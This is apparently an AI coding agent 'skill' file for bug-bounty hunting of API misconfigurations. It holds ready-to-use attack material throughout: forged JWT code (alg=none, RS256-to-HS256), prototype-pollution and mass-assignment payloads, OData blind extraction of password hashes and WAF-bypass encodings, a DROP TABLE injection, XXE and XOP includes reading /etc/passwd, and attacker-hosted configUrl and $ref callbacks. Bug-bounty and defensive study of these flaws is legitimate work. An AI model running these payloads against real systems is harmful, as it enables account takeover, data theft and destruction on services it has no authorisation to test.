---
name: api-misconfig
description: "Hunt API security misconfiguration — mass assignment, JWT attacks, prototype pollution, CORS, HTTP verb tampering. Mass assignment: send {is_admin:true, role:admin, verified:true} on profile/account/reset endpoints — server blindly applies. JWT: alg=none, weak HMAC bruteforce, kid path traversal, JWK injection, token confusion. Prototype pollution: __proto__ injection in JSON merge / Object.assign / lodash _.merge → polluted prototype reaches sink (RCE in Node, XSS in browser). CORS: wildcard with credentials, null origin, regex with subdomain takeover, postMessage origin checks. HTTP verb: GET-bypass-CSRF, X-HTTP-Method-Override, TRACE enabled. Detection: API responses with extra fields, JWTs in headers (decode at jwt.io), CORS preflight responses. Use when hunting API misconfigs, JWT flaws, mass-assignment, prototype pollution, CORS bypasses."
---

# api-misconfig — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-api-misconfig`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from api-misconfig) ═══

## 12. API SECURITY MISCONFIGURATION

### Mass Assignment
```javascript
User.update(req.body)  // body has {"role": "admin"} → privilege escalation
```

### JWT None Algorithm
```python
header = {"alg": "none", "typ": "JWT"}
payload = {"sub": 1, "role": "admin"}
token = base64(header) + "." + base64(payload) + "."  # no signature
```

### JWT RS256 → HS256 Algorithm Confusion
```python
# Get server's public key from /.well-known/jwks.json
# Sign token with public key as HMAC secret
token = jwt.encode({"sub": "admin", "role": "admin"}, pub_key, algorithm="HS256")
# Server uses RS256 key as HS256 secret → accepts it
```

### Prototype Pollution
```javascript
// Server-side — Node.js merge without protection
{"__proto__": {"admin": true}}
{"constructor": {"prototype": {"admin": true}}}
// URL: ?__proto__[isAdmin]=true&__proto__[role]=superadmin
```

### CORS Exploitation
```bash
# Test: reflected origin + credentials
curl -s -I -H "Origin: https://evil.com" https://target.com/api/user/me
# If: Access-Control-Allow-Origin: https://evil.com + Access-Control-Allow-Credentials: true
# → CRITICAL: attacker reads credentialed responses
```

---

## OData $filter / $select / $expand WAF-Blacklist Bypass (2024-2026 surface)

OData (Open Data Protocol) is the query layer behind **SharePoint, Microsoft Dynamics 365 / Power Platform, SAP NetWeaver Gateway / Fiori,** and any ASP.NET WebAPI project using `Microsoft.AspNetCore.OData`. It exposes SQL-shaped query operators (`eq`, `ne`, `and`, `or`, `substringof`, `startswith`, `tolower`, `concat`, `replace`) that look SQL-ish but are NOT SQL — meaning keyword-blacklist WAFs routinely fail open on OData traffic.

### Attack class 1 — Boolean-logic blind extraction via `startswith` / `substringof`

```
GET /_api/data/contacts?$filter=startswith(adx_identity_passwordhash,'a')
GET /_api/data/contacts?$filter=startswith(adx_identity_passwordhash,'aa')
```

Iterate prefix character-by-character; cardinality of the response (or `@odata.count`) is the boolean oracle that confirms the prefix is correct. No SQLi engine needed, no `'`/`--` characters — the WAF sees only legitimate OData keywords. Extracted Microsoft Dynamics 365 / Power Apps Portals **password hashes, names, emails, addresses, financial data** in Dec 2023; Microsoft patched May 2024. ([Stratus Security writeup](https://www.stratussecurity.com/post/critical-microsoft-365-vulnerability), [The Hacker News coverage Jan 2025](https://thehackernews.com/2025/01/severe-security-flaws-patched-in.html))

### Attack class 2 — `$orderby` / `$select` column-disclosure bypass

```
GET /api/data/v9.0/contacts?$orderby=emailaddress1 desc&$select=fullname
```

`$orderby` accepts column names the user has no `$select` permission for, but the engine still sorts on them — the returned order leaks the protected column. Column-level ACLs are enforced on the projection (`$select`) but NOT on `$orderby` / `$filter` — same protected column, different code path. Second Stratus finding in the same Dynamics 365 disclosure; "more dangerous than the first because it directly returned the data" per Stratus.

### Attack class 3 — `$batch` multipart/mixed → per-request WAF signatures miss sub-operations

```
POST /odata/$batch  Content-Type: multipart/mixed; boundary=batch_1
--batch_1
Content-Type: application/http
GET Users?$filter=1 eq 1 HTTP/1.1
--batch_1--
```

WAFs that scan only the outer request body (or that don't natively parse `multipart/mixed`) skip every inner operation. ModSecurity refused `multipart/mixed` historically ([Issue #3296](https://github.com/owasp-modsecurity/ModSecurity/issues/3296)); F5 added native batch parsing only in Advanced WAF v16.1 ([F5 SAP-Fiori advisory](https://www.f5.com/company/blog/securing-sap-fiori-http-batched-requests-odata-with-f5-advance)). The 2025 WAFFLED paper ([arXiv 2503.10846](https://arxiv.org/html/2503.10846v1)) generalises the parsing-discrepancy bypass class across 5 major WAFs.

### Attack class 4 — Encoded / non-canonical operator → keyword-blacklist bypass

```
GET /api?%24filter=Name%20eq%20'x'%20or%201%20eq%201   # URL-encoded $
GET /api?%2524filter=...                                # double-encoded
GET /Users(1)/$value                                    # path-segment style
```

Mixed-case operators (`Eq`, `EQ`) and obscure ones (`substringof`, `tolower`, `concat`, `replace`) look unlike `SELECT`/`UNION` so SQLi-keyword signatures never fire. WAFs that key on the literal string `$filter` see neither form — but the OData server normalises both before evaluating the predicate. Documented since Kalra Black Hat AD 2012; canonical OData-vs-WAF impedance mismatch. ([OWASP Double Encoding](https://owasp.org/www-community/Double_Encoding))

### Attack class 5 — OData → real SQLi when library passes filter raw

```
$filter=Name eq 'x'); DROP TABLE Users--'
```

Only triggers when the OData layer string-concatenates into SQL instead of using LINQ. Documented in [OData/WebApi Issue #2352](https://github.com/OData/WebApi/issues/2352). The XML-deserialisation variant: **CVE-2019-17554** (Apache Olingo OData 4.0.0-4.6.0, XXE via `<!DOCTYPE foo [<!ENTITY x SYSTEM "file:///etc/passwd">]>` in `application/xml` body, CVSS 7.5). DoS variant: **CVE-2018-8269** (Microsoft.Data.OData deep `$filter` recursion → stack overflow).

### Bonus — `$expand` navigation-property IDOR

```
GET /Orders?$expand=Customer($expand=PaymentMethods($expand=Card))
```

Authorisation decorators applied to top-level entity sets; the engine joins along navigation properties without re-checking ACL on the joined entity. Same root cause as the 2021 PowerApps Portals 38M-record mass leak ([UpGuard writeup](https://www.upguard.com/breaches/power-apps)).

### Detection heuristics

- Response headers: `OData-Version: 4.0` / `DataServiceVersion: 3.0`; URL paths `/_api/`, `/odata/`, `/_vti_bin/`, `/api/data/v9.x/`, `/sap/opu/odata/`.
- Try `$metadata` → if anonymous, the full schema (entity sets, navigation properties, function imports) is yours.
- Probe each entity set with `$filter=1 eq 1`, `$top=1`, `$select=*`, then `$orderby=<column-you-shouldnt-see>` for column-level ACL.
- Send the same payload three ways (`$filter=`, `%24filter=`, `%2524filter=`) and through `$batch` — divergent WAF behaviour confirms the parser-discrepancy bug.

---

## NSwag / Swagger / OpenAPI Spec Exposure (2024-2026 surface)

NSwag is the Swagger/OpenAPI toolchain for ASP.NET Core. Default routes (`/swagger`, `/swagger/v1/swagger.json`, `/swagger/index.html`) ship enabled in many .NET 6/7/8 projects and developers leave them on in production. The exposed spec discloses every endpoint, HTTP methods, parameter names + types + formats + max-lengths, models, validation rules — a complete attack-map in JSON.

### Default discovery paths (cross-references `web2-recon`)

```
# NSwag / Swashbuckle (ASP.NET Core)
/swagger, /swagger/index.html, /swagger/v1/swagger.json, /swagger/v2/swagger.json, /swagger/v3/swagger.json
/swagger-ui, /swagger-ui/, /swagger-ui.html, /api-docs
/nswag, /nswag/index.html, /api/swagger, /api/swagger.json, /api/openapi.json

# Generic OpenAPI
/openapi, /openapi.json, /openapi.yaml, /.well-known/openapi.json

# Java / Spring (Springfox / springdoc)
/v2/api-docs, /v3/api-docs, /v3/api-docs.yaml, /swagger-resources

# Python (FastAPI / Connexion)
/docs, /redoc, /openapi.json

# Quarkus
/q/openapi, /q/swagger-ui

# GraphQL adjacent
/graphql, /graphiql, /playground, /altair, /voyager
```

Tools: `kiterunner` natively eats OpenAPI; `sj` (Swagger Jacker), `apidetector`, `XSSwagger`.

### Attack chains

**A. Spec disclosure → mass IDOR / BOLA.** Spec lists every `GET /api/v1/users/{userId}/...`. `jq '.paths | keys' swagger.json` → swap `{userId}` for victim's ID via Autorize/`ffuf -mc 200`. Common case: spec leaks `/api/admin/users/{id}/reset-password` documented but missing `[Authorize(Roles="Admin")]` on the controller — low-priv ATO.

**B. Spec disclosure → mass-assignment payload construction.** `components.schemas.UserUpdateDto` enumerates every model field including `isAdmin`, `emailVerified`, `tenantId`, `role`. Attacker copies the schema verbatim into `PATCH /users/me` and adds the privileged fields. Server's `[FromBody]` binder accepts them when DTOs aren't split into read-vs-write models.

**C. Hidden endpoints.** Specs document `/internal/*`, `/debug/*`, `/v0/*`, `/legacy/*` routes that no front-end UI references. Reachable but uncovered by WAF rules and often skipped during auth reviews.

**D. Swagger UI configUrl takeover.** Swagger UI loads its config from `?configUrl=`. If unsanitised, attacker hosts an evil OpenAPI spec, sends victim a link to the *legitimate* Swagger UI with `?configUrl=https://evil/spec.json`. Spec routes point back at the legitimate origin so the victim's "Try It Out" clicks fire same-origin authenticated requests. ([HackerOne #3124103 — U.S. DoD Swagger UI Injection, May 2025](https://hackerone.com/reports/3124103))

### Disclosed cases

- **CVE-2018-25031** — Swagger UI ≤ 4.1.2 spec-injection via URL parameter; affects org.webjars:swagger-ui broadly (embedded in Swashbuckle and NSwag bundles).
- **Swagger UI DOM XSS (3.14.1 → 3.38.0)** — outdated bundled DOMPurify + remote-spec-load → arbitrary JS in victim browser ([Vidoc Security Lab writeup](https://blog.vidocsecurity.com/blog/hacking-swagger-ui-from-xss-to-account-takeovers), [PortSwigger Daily Swig](https://portswigger.net/daily-swig/widespread-swagger-ui-library-vulnerability-leads-to-dom-xss-attacks)). Reported live on PayPal, Atlassian, Microsoft, GitLab, Yahoo.
- **HackerOne #3124103** — U.S. Department of Defense, Swagger UI Injection (May 2025).
- **HackerOne #2534300** — Ionity GmbH, HTML injection in Swagger UI.
- **HackerOne #1656650** — Reflected XSS via Swagger UI `url=` parameter.
- **CloudSEK threat-intel (2024)** — actors abuse exposed `swagger-ui` to invoke a verified-business WhatsApp send-message endpoint, impersonating the company to its customers. 6,000+ exposed Swagger UI instances on Shodan at time of writing. ([CloudSEK report](https://www.cloudsek.com/threatintelligence/threat-actors-use-exposed-swagger-ui-to-misuse-a-companys-endpoints-and-target-customers))
- **CVE-2023-38337** — `rswag` (Ruby Swagger toolchain) directory traversal — reminder that the spec endpoint is itself an attack surface.

### Detection checklist

1. httpx-probe every path above across the full subdomain set; flag 200 with `Content-Type: application/json` AND body matching `"swagger"` or `"openapi"`.
2. For every hit: `jq '.paths | keys' swagger.json` → feed to kiterunner / Autorize.
3. `jq '.components.schemas' swagger.json` → mass-assignment field candidates.
4. Banner the Swagger UI HTML for version string; map to the CVE-2018-25031 / DOM-XSS table.
5. Test `?configUrl=` and `?url=` parameter handling on every Swagger UI hit.

---

## Related Skills & Chains

- **`ato`** — Mass assignment on signup/profile is the fastest path to admin. Chain primitive: API mass assignment + `ato` → `role=admin` set on signup → ATO via privileged role on first login.
- **`auth-bypass`** — JWT flaws collapse the entire auth layer. Chain primitive: JWT `alg=none` + `auth-bypass` → impersonate any user by setting `sub` to victim ID, no signature required.
- **`rce`** — Prototype pollution gadgets in Node.js dependencies (lodash, mongoose, jQuery) reach `child_process.spawn`. Chain primitive: Prototype pollution (`__proto__.shell=true`) + `rce` (Node.js gadget chain) → RCE on the API node.
- **`subdomain`** — CORS regex with wildcard subdomain trusts a takeoverable host. Chain primitive: CORS allowlist `*.target.com` + subdomain takeover → attacker-controlled origin reads credentialed API responses.
- **`security-arsenal`** — Load the JWT Attack Payloads section (alg=none, kid path traversal, JWK injection, embedded JWK) and the Mass-Assignment Field Wordlist (`is_admin`, `role`, `verified`, `permissions`, `org_id`, `tenant_id`).
- **`triage-validation`** — Apply the Server-Policy-vs-State gate: a permissive CORS header alone is informational; demonstrate actual cross-origin credentialed read of sensitive data before reporting.

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/api-sec.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_2 technique cards folded into this skill:_

- `mass-assignment-cwe-915.md`
- `web-api-pentesting.md`

## Cross-references (full text lives in the sibling skill)

- `express-prototype-pollution-gadgets.md` — primary home: `prototype-pollution` skill
- `grpc-web-pentest.md` — primary home: `grpc-web` skill
- `json-xml-yaml-hacking.md` — primary home: `deserialization` skill
- `login-bypass.md` — primary home: `auth-bypass` skill
- `nodejs-proto-prototype-pollution.md` — primary home: `prototype-pollution` skill
- `rsql-injection.md` — primary home: `sqli` skill

## Cards

<!-- card:mass-assignment-cwe-915.md -->
### ▸ Mass Assignment (CWE-915) / BOPLA
*source: `methodology/cards/vuln/mass-assignment-cwe-915.md`*

# Mass Assignment (CWE-915) / BOPLA

`pentesting-web/mass-assignment-cwe-915.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/mass-assignment-cwe-915.md)

> APIs that bind user JSON directly onto models without a field allow-list let any user set privileged properties (roles/isAdmin, ownerId/tenantId, price/credit, backend processing flags) to escalate privilege, pivot tenants, tamper with business logic, or chain to RCE/SSRF.

## Fire when you see (fingerprints)
- Self-service create/update endpoints: PUT/PATCH /api/users/{id}, PATCH /me, PUT /profile, PUT /api/orders/{id}, POST /api/checkout
- GraphQL mutations updateProfile/editUser/saveCart/completeCheckout
- Response echoes server-managed fields (roles, status, isAdmin, permissions, ownerId, tenantId) not sent in request
- Same object returned by both read and update route but UI edits only a subset
- Backend serializer accepts unknown fields without rejecting; validation errors leak hidden property names/types
- Auto-binding frameworks: Rails, Laravel/Eloquent, Django ModelForm fields='__all__', Spring/Jackson, ASP.NET model binding, Express/Mongoose findByIdAndUpdate(req.body), Sequelize, Go structs, FastAPI/Pydantic


## Detection
- Baseline update with only safe fields, capture full JSON response structure (leaks schema)
- Repeat update including a crafted privileged field; if response persists it → mass assignment
- If key rejected, retry via nested objects, arrays, alternate casing, PATCH / JSON Merge Patch / GraphQL mutations
- Diff GET response vs POST/PUT/PATCH body for discount/credit/role/status/internal fields to replay in write
- Fetch /swagger.json, /v2/api-docs, /openapi.json, GraphQL introspection for hidden input fields
- Error oracle: send unexpected key with wrong type to see if server tried to bind it
- CLI schema diff: curl … | jq -r 'paths(scalars)|map(tostring)|join(".")'|sort -u ; strings app.*.js | grep -iE 'role|admin|isAdmin|permission|status|tenant|owner|discount|credit'


## Exploitation
- Role escalation: include roles/isAdmin/permissions in your own user update, then re-auth/refresh token to realize privileged session
- Tenant/ownership pivot: set ownerId/organizationId/accountId/tenantId to move session, cart, invoice, API key, or ticket into another tenant → BOLA/IDOR write primitive
- Business-flow tampering: echo back credit/chosen_discount/price/coupon/refundAmount/approved in write → free purchases, over-refunds, approval bypass
- Backend-processing fields: set templateId/conversionParams/exportFormat/webhookUrl/filePath → downstream command injection, SSRF, arbitrary workflow
- Try create flows too (POST /register, /users, invite) — some reject role on edit but accept on creation
- Nested payloads: {"profile":{"organizationId":7}}, {"order":{"owner":{"id":7}}}, {"user":{"team":{"id":1}}}


## Escalation
- Mass assignment → role=admin privilege escalation → admin UI/endpoints
- → cross-tenant BOLA via ownerId/organizationId reassignment
- → RCE/SSRF via backend processing option (classic: video object internal conversion param reaching a shell command)
- → financial impact (free goods, over-refund) via checkout/billing field binding


## Bypasses
- Edit route rejects role but create/register/invite route accepts it
- Nested objects/arrays/alternate casing bypass naive key filters
- Partial-update verbs (PATCH / JSON Merge Patch / GraphQL) hit alternate handlers lacking the UI-form protection


## Payloads
```
PUT /api/users/12934 {"id":12934,"email":"...","roles":[{"id":1,"description":"ADMIN role","name":"ADMIN"}]}
role / roles / isAdmin / permissions / verified / emailVerified / kycStatus
ownerId / organizationId / tenantId / accountId / userId
price / discount / credit / balance / limit / refundAmount / status
templateId / conversionParams / exportFormat / webhookUrl / filePath
GraphQL: __type(name:"UpdateUserInput"){inputFields{name}}
```


## Tools
- curl + jq (schema diffing)
- strings + grep (bundle role/field mining)
- GraphQL introspection
- Swagger/OpenAPI doc fetch


## Notes
- Broken Access Control (OWASP A01:2021); now OWASP API3:2023 BOPLA (merged API6:2019 Mass Assignment + API3:2019 Excessive Data Exposure)
- Writable fields often appear first in responses; the read side = excessive data exposure
- JWT-claim roles usually need logout/login or token refresh to take effect
- Secure pattern = explicit DTO/allow-list (Rails strong params, Laravel $fillable, Django explicit fields, Spring DTO, Go json:"-" + DisallowUnknownFields, Pydantic extra:forbid)


## Related
- pentesting-web/idor.md
- pentesting-web/web-api-pentesting.md#excessive-data-exposure-in-api-responses-api32023-read-side
- network-services-pentesting/pentesting-web/nodejs-express.md

---

<!-- card:web-api-pentesting.md -->
### ▸ Web API Pentesting Methodology
*source: `methodology/cards/vuln/web-api-pentesting.md`*

# Web API Pentesting Methodology

`pentesting-web/web-api-pentesting.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/web-api-pentesting.md)

> Structured methodology for SOAP/REST/GraphQL/Firebase APIs covering discovery, SOAPAction spoofing, MTOM/XOP file-read/SSRF, OpenAPI $ref SSRF, broken function/object/property-level authz (tRPC, BOLA, excessive data exposure), request-signature forgery and client-side-crypto trust flaws.

## Fire when you see (fingerprints)
- ?wsdl / application.wadl / openapi.json / swagger.json / /api-docs endpoints
- POST /api/trpc/<router>.<procedure> with JSON body wrapped as {"input":{...}}
- Content-Type negotiation accepting x-www-form-urlencoded / application/xml / application/json
- /v1/ /v2/ versioned API path directories
- X-Signature header or amount=..&hash=.. signed request/URL params
- multipart/related; type="application/xop+xml" (Apache CXF MTOM)
- JSON embedded in __NEXT_DATA__ / window.__INITIAL_STATE__
- Bearer tokens / session cookies on JSON endpoints
- ASMX SOAP operations; SOAPAction header


## Detection
- Discover docs: fetch ?wsdl, application.wadl, openapi.json/swagger.json/api-docs; render with Swagger UI/SoapUI/Wsdler
- Enumerate routes with Kiterunner (kr scan/brute with route-kite wordlists)
- Compare every JSON field returned vs what UI renders; request ?include=/?expand=/?fields=/?populate= to surface hidden properties
- Vary HTTP method (GET/POST/PUT/DELETE/PATCH) and Content-Type to trigger parsing/authz differences
- Two-user diff: read user B's object with user A's creds (BOLA); schema-guided via Schemathesis object_level_authorization check
- SOAP: compare result element vs valid baseline (ASMX can return 200 OK with SQL error in XML body)
- Confirm server-side OpenAPI processing with external $ref to unique attacker HTTPS URL (fetch from importer env, not browser)
- Inspect client JS/mobile app for signing code (createHmac, CryptoJS.HmacSHA256, crypto.subtle.sign, Mac.getInstance) and hard-coded keys


## Exploitation
- SOAPAction spoofing: body of restricted op B with SOAPAction of allowed op A (gateway authorizes on header) or vice-versa (service dispatches on header); also SOAP 1.2 Content-Type action param; CVE-2012-3451 (Apache CXF)
- Apache CXF MTOM/XOP CVE-2022-46364: convert SOAP body to multipart/related, replace param with <xop:Include href="file:///etc/passwd"/> → file read if reflected, blind SSRF with http:// otherwise
- OpenAPI external $ref SSRF/LFI: submit document whose schema $ref points at attacker URL / internal addr / file:// when parser resolves server-side (incl. Git-revision loaders that skip restrictions)
- tRPC/Zod BFLA: protectedProcedure authenticates but not authorizes — low-priv user calls admin procedures (POST /api/trpc/backgroundMigrations.retry with {"input":{...}})
- Client-selected table in JSON CRUD (JCTables getdatarow/updatecell) — arbitrary table read/write without SQLi due to missing access check
- Zimbra SaveDraftRequest delegated-send identity confusion: send as another local account without send-as rights
- Excessive data exposure (API3:2023): harvest secrets/flags/other-user PII from fully-serialized objects in list/search/autocomplete/export/public-profile responses
- Request-signature forgery: recompute md5(amount+orderId) with no secret; hash-length-extension on hash(secret||msg); ambiguous no-delimiter encoding (Flickr foo=bar == foob=ar); add unsigned params / param pollution; strip or empty signature; replay when no nonce/expiry; reproduce signature with client-side key
- Client-generated encrypted results (MakeSense): use public-JS AES-GCM key+nonce to forge ciphertext for arbitrary JSON (e.g. stored-XSS markup) server accepts without binding to original input


## Escalation
- BOLA/BFLA read → write → privileged action (job control, migrations, tenant maintenance)
- SSRF (MTOM/XOP or OpenAPI $ref) → file read of systemd units/proc cmdline/proc environ → credentials → deeper access
- tRPC migration-retry → data corruption via non-idempotent restart races + worker/DB starvation DoS
- Signature forgery → price/user-id/anti-automation tampering with financial impact
- Client-crypto forgery → stored XSS reaching a reviewer/admin view


## Bypasses
- 200 OK HTTP status masking SQL error in SOAP XML body — compare to baseline not status
- CDATA tags to insert payload while keeping XML valid when DTD restricted (XXE)
- multipart/related + XOP reaches vulnerable CXF code path missed by plain text/xml bodies
- HMAC does not fix ambiguous tuple encoding — move chars between names/values keeping signed string identical
- Parameter pollution: duplicate param so verifier and app read different copies


## Payloads
```
curl -X POST .../api/trpc/backgroundMigrations.retry -b COOKIES --data '{"input":{"name":"<migration>"}}'
<xop:Include href="file:///etc/passwd"/> inside application/xop+xml multipart root part
"$ref": "https://callback.example/schema.json#/components/schemas/Test"
curl -G .../index.php -d option=com_jctables -d format=json -d task=getdatarow -d tn=joom_users -d idx=id -d rid=24
SOAPAction: "http://tempuri.org/A" with <B> body
key = sha256(public_js_string); b64(iv + AESGCM(key).encrypt(iv, json_body))
```


## Tools
- Kiterunner (kr)
- SoapUI, Burp Wsdler extension
- WADLer (pipx install wadler; synthetic request per WADL method — scope-check base URL first)
- Schemathesis (object_level_authorization, ignored_auth checks)
- sj (Swagger/OpenAPI auditor)
- Postman (import OpenAPI → collection)
- Cherrybomb, Astra, restler-fuzzer, automatic-api-attack-tool
- Logger++ API filters, VAmPI practice lab


## Notes
- AuthN != AuthZ is the recurring theme; a 200 is only a lead, always cross-user/role compare
- CORS vs CSRF are distinct trust boundaries: exploitable CORS reads response, CSRF only triggers state change
- After file-read SSRF prize targets: /etc/systemd/system/*, /lib/systemd/system/*, /proc/<pid>/cmdline, /proc/<pid>/environ
- Hard-coded client signing key is CWE-321


## Related
- pentesting-web/graphql.md
- pentesting-web/idor.md (BOLA, composite object IDs)
- pentesting-web/mass-assignment-cwe-915.md
- network-services-pentesting/pentesting-web/swagger-openapi-ui.md
- pentesting-web/sql-injection/
- pentesting-web/parameter-pollution.md
- crypto/hashes (length extension, ambiguous tuple hashing)

---

